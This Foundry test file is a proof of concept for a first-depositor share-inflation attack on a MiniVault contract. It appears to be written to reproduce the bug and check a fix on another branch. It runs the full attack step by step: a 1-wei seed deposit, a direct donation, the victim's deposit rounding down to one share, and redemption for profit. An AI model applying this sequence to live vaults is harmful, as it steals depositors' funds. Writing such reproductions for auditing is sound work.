// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";
import {MiniVault, IERC20} from "../src/MiniVault.sol";

/// @dev Minimal ERC20 used as the vault's underlying asset for the PoC.
contract MockERC20 {
    string public name = "Mock Token";
    string public symbol = "MOCK";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) {
            allowance[from][msg.sender] = allowed - amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// @notice Proof of concept for the first-depositor share-inflation attack on MiniVault.
/// @dev    Run on the `master` branch: the exploit SUCCEEDS, reproducing the vulnerability.
///         On the `fixed` branch the same scenario is bounded and the attacker no longer profits.
contract MiniVaultInflationPoC is Test {
    MockERC20 internal token;
    MiniVault internal vault;

    address internal attacker = makeAddr("attacker");
    address internal victim = makeAddr("victim");

    uint256 internal constant DONATION = 10_000 ether;
    uint256 internal constant VICTIM_DEPOSIT = 20_000 ether;

    function setUp() public {
        token = new MockERC20();
        vault = new MiniVault(IERC20(address(token)));

        token.mint(attacker, DONATION + 1);
        token.mint(victim, VICTIM_DEPOSIT);
    }

    function test_inflationAttack_stealsVictimDeposit() public {
        // 1. Attacker seeds the empty vault with 1 wei and mints exactly 1 share.
        vm.startPrank(attacker);
        token.approve(address(vault), type(uint256).max);
        uint256 attackerShares = vault.deposit(1);
        assertEq(attackerShares, 1, "attacker holds the only share");

        // 2. Attacker donates assets directly, inflating the price of that one share.
        token.transfer(address(vault), DONATION);
        vm.stopPrank();

        // 3. Victim deposits a large amount at the now-inflated exchange rate.
        vm.startPrank(victim);
        token.approve(address(vault), type(uint256).max);
        uint256 victimShares = vault.deposit(VICTIM_DEPOSIT);
        vm.stopPrank();

        // The victim's 20,000-ether deposit rounds down to a single share.
        assertEq(victimShares, 1, "victim's large deposit yields only 1 share");

        // 4. Attacker redeems their single share and captures half the pooled assets.
        vm.prank(attacker);
        uint256 attackerOut = vault.redeem(1);

        uint256 attackerInvested = DONATION + 1;
        assertGt(attackerOut, attackerInvested, "attacker walks away with a profit");

        uint256 profit = attackerOut - attackerInvested;
        console2.log("attacker profit (wei):", profit);
        // Attacker captured ~5,000 ether straight out of the victim's deposit.
        assertApproxEqAbs(profit, 5_000 ether, 1e6, "attacker stole ~5000 ether");

        // 5. The victim is left underwater: their share redeems for far less than deposited.
        vm.prank(victim);
        uint256 victimOut = vault.redeem(victimShares);
        assertLt(victimOut, VICTIM_DEPOSIT, "victim redeems less than they deposited");
        console2.log("victim loss (wei): ", VICTIM_DEPOSIT - victimOut);
    }
}
